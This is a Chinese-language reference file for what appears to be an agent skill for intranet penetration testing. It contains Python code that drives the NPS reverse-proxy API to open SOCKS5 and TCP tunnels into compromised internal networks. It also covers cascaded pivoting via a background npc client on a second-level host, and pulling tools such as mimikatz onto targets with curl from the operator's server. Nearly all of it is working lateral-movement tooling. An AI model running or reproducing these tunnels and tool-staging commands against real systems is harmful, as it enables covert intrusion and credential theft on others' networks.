# NPS 隧道 / 级联 API 完整实现

本 reference 是 [nps-operator SKILL.md](../SKILL.md) 隧道函数的完整 Python 实现与 NPS endpoint 字段详解。SKILL.md 只放决策树；本文件放可落地的代码与字段语义。

依赖 [intranet-pentest/references/nps-api-template.md](../../intranet-pentest/references/nps-api-template.md) 已定义的 `api()` / `NPS` / `list_clients()`，**不重复实现**。

```python
# nps_tunnel_api.py —— 隧道/级联扩展，依赖 nps-api-template 的 api() 与 NPS
import requests, time
# from nps_api_template import api, NPS, list_clients   # 复用基础层

NPS = "http://<NPS服务端IP>:18080"  # 与 nps-api-template 同一变量

def api(path, **params):
    """复用 nps-api-template 的 api；此处仅放存根保证本文件可独立读"""
    return requests.post(NPS + path, data=params).json()
```

## NPS 隧道模型

NPS 的隧道（host）=一条"在服务端监听某 `server_port`，把流量按 `mode` 转发给指定客户端"的规则。

- **`mode=socks5`**：服务端在 `server_port` 起 SOCKS5，客户端 npc 把请求隧道回客户端所在内网。
- **`mode=tcp`**：服务端在 `server_port` 起 TCP 监听，把连接转发给客户端所在的 `target`（`ip:port`），等于反向端口映射。

endpoint 路由族（NPS 1.x web panel）：
- `/index/addhost` — 创建隧道（host）
- `/index/gethost` — 列隧道
- `/index/edithost` — 改（启停走 remark/`StopNow`）
- `/index/delhost` — 删

> 不同 NPS 版本路由名可能有差异（`/index/addhost` vs `/client/addhost`）。若某版本 404，先 `list_clients` 确认 server 正常，再去 web panel F12 看真实路由名替换。本文件按 1.x panel 路由写。

---

## create_socks5_tunnel

```python
def create_socks5_tunnel(cid, server_port, remark=""):
    """在客户端 cid 上建 SOCKS5 隧道，服务端监听 server_port。
    返回 host dict。建前应先 list_tunnels 确认端口未占、list_clients 确认 cid 在线。"""
    r = api("/index/addhost",
            client_id=str(cid),
            mode="socks5",
            server_port=str(server_port),
            remark=remark or f"socks5-{cid}-{server_port}")
    return r

# 用法：建完让 proxychains 指向 127.0.0.1:server_port
#   [ProxyList]
#   socks5 127.0.0.1 <server_port>
```

字段语义：
- `client_id` — 客户端 Id（`list_clients()` 返回的 `Id`，不是 `VKey`）。
- `server_port` — 服务端监听端口。proxychains 走 `127.0.0.1:<这个端口>`。
- `remark` — 必须**语义化**起名（如 `web-socks5-10.0.0.5`），便于级联链排错时一眼认。

---

## create_tcp_tunnel

```python
def create_tcp_tunnel(cid, server_port, target, remark=""):
    """TCP 端口映射：把客户端所在内网的 target(ip:port) 映射到服务端 server_port。
    典型用途：映射内网 445/3389/3306 到服务端，本地直接 127.0.0.1:server_port 连。"""
    r = api("/index/addhost",
            client_id=str(cid),
            mode="tcp",
            server_port=str(server_port),
            target=target,                # 如 "10.0.0.8:445"
            remark=remark or f"tcp-{cid}-{server_port}->{target}")
    return r
```

注意 `target` 是**客户端视角可达的内网地址**，不是服务端视角。即客户端 npc 在的内网里那台机的 `ip:port`。

---

## 级联拓扑（setup_cascade）

级联穿透用于"第二级内网机不出网，但能从第一级已上线机的隧道访问"——把第二级 npc 下发到第二级机，让它反向连第一级的隧道端口，形成"蜈蚣链"。

拓扑（IP 为示意）：

```
[攻击桥] ── 反向 ── [NPS server :8024 bridge]
                         │ (第一级客户端在线，cid=A, 内网 10.0.0.0/24)
                         │  create_socks5_tunnel(A, 1080) → 攻击桥用 127.0.0.1:1080 走代理进 10.0.0.0/24
                         ▼
                  [第一级机 10.0.0.5]  (能访问第二级网段 192.168.56.0/24)
                         │ 在第一级机上：
                         │   1. create_tcp_tunnel(A, 28024, "10.0.0.5:8024")  ← 把第一级机的 8024 映射出来?  ❌ 错
                         │   正确做法见下
```

**正确级联做法**：第二级 npc 要连"上一级机上的 8024"，所以需要在**上一级机的 8024 监听上做反向接入**。两种落地：

1. **第一级机上额外起一个 NPS bridge 中继**（复杂，一般不用）。
2. **TCP 隧道把第一级机的 8024 映射到服务端某端口，第二级 npc 连 `服务端IP:该端口`**——但这会把第一级 8024 暴露到服务端面，且第二级 npc 连的是服务端不是第一级，破坏级联语义。

实操中**最稳的级联**是：第一级机自己起 npc（已上线到 server），然后在**第一级机本机**额外跑一个 NPS server 实例（端口自选）作"中间 server"，第二级 npc 连第一级机的这个中间 server。本函数抽象这一过程：

```python
def setup_cascade(head_cid, tail_target_tail_ip, via_server_port=8024):
    """级联：在已上线第一级 head_cid 上再起一个 NPS server 作中继，
    第二级 npc 连第一级机的中继 server 端口。
    head_cid 必须已在线；tail_target_tail_ip 是第二级机在第一级视角的 IP。
    返回中继 server 的接入信息（供第二级 npc 用）。
    实际部署需在第一级机上装/起 nps server——本函数给出命令序列，落地用 exec_cmd。"""
    # 1. 在第一级机上下发一个 nps server（或用已有的）
    #    略，复杂度高，建议只在确需级联时单独写 deploy 脚本
    # 2. 第二级 npc 连第一级机中继：
    cmd = f"setsid ./npc_linux_amd64 -server=<第一级机内网IP>:{via_server_port} -vkey=auto > /tmp/npc2.log 2>&1 &"
    # 注意：第二级 npc 上线后，它对**第一级的中继 server** 来说就是一个普通客户端，
    # 此时在第一级的中继 server 上再 create_socks5_tunnel(第二级client_id, port2) 即可访问第二级网段。
    # 攻击桥最终走两级 proxychains：先 127.0.0.1:port1（入一级），再一级机本地起 socks 连 port2（入二级）。
    return {"relay_cmd_on_head": cmd, "via_server_port": via_server_port}
```

级联是 NPS 最易错的场景。**落地前必读**：
- 第一级机能否路由到第二级网段（`ip route` / `route print` 确认），不通就放弃级联改路线。
- 第二级 npc 架构匹配第二级机（见 [remote-cmd-execution](../../remote-cmd-execution/SKILL.md) §5 NPC 架构选择）。
- 级联链身份核验按 [SKILL.md](../SKILL.md) §级联上线身份核验 SOP 走，**不要按 `Addr` 认第二级机**。

---

## list_tunnels

```python
def list_tunnels(client_id=None):
    """列出服务端所有隧道（host）。client_id 给了就只返回该客户端的。"""
    data = api("/index/gethost", offset="0", limit="500",
               **({"client_id": str(client_id)} if client_id else {}))
    rows = data.get("rows", []) if isinstance(data, dict) else data
    return rows
```

返回行字段（NPS 1.x）：`Id`（host id，删/改用）、`Client.Id`/`client_id`、`Mode`、`ServerPort`、`Target`、`Remark`、`NowVerify`、`RunStatus`（是否在跑）。

---

## stop_tunnel / delete_tunnel

```python
def stop_tunnel(host_id):
    """停止隧道（保配置，可再 start）。edithost 把 RunStatus 置停。"""
    return api("/index/edithost", id=str(host_id), StopNow="1")

def delete_tunnel(host_id):
    """彻底删隧道。删前应先 stop。级联链按反向删（末级先删）。"""
    return api("/index/delhost", id=str(host_id))
```

---

## Bridge 端口文件共享（44944）

NPS server 的 bridge 端口（默认 8024 上线）之外，常另起一个文件服务端口（约定 44944）跑 dist 目录文件下载。用途是目标机不出网时，`exec_cmd` 里 `curl http://<server>:44944/files/xxx` 从服务端拉预置工具。

- **dist 目录预置工具清单**见 [intranet-pentest/references/nps-api-template.md](../../intranet-pentest/references/nps-api-template.md) §NPS 工具集（fscan/mimikatz/SharpHound/npc 等，命名 `工具名_平台_架构`）。
- **优先级**：优先用 `push_tool` / `upload_file` 直接下发；44944 HTTP 拉取是**NPS 文件功能异常时的备份**（对齐 [remote-cmd-execution](../../remote-cmd-execution/SKILL.md) §3）。
- **端口在 `nps.conf` 里配**：服务端 `<NPS安装>/conf/nps.conf` 的 `bridge_port`（上线）与文件服务端口分开设。改了要 `npc`/`nps` 重启。

---

## 最小可用脚本模板

```python
import requests
NPS = "http://<server>:18080"
def api(path, **p): return requests.post(NPS+path, data=p).json()

cid = <已上线第一级客户端Id>
port = 11080  # 服务端监听端口，先 list_tunnels 确认未占

# 1. 建隧道
api("/index/addhost", client_id=str(cid), mode="socks5",
    server_port=str(port), remark="websocks-10.0.0.5")
# 2. 配 proxychains: socks5 127.0.0.1 11080
# 3. 核验身份（不要信 Addr）
print(api("/client/execcmd", id=str(cid),
          cmd="ip a").get("output",""))  # 注意 execcmd 走 .text，这里示意
# 4. 用完删
# api("/index/delhost", id=str(host_id))
```
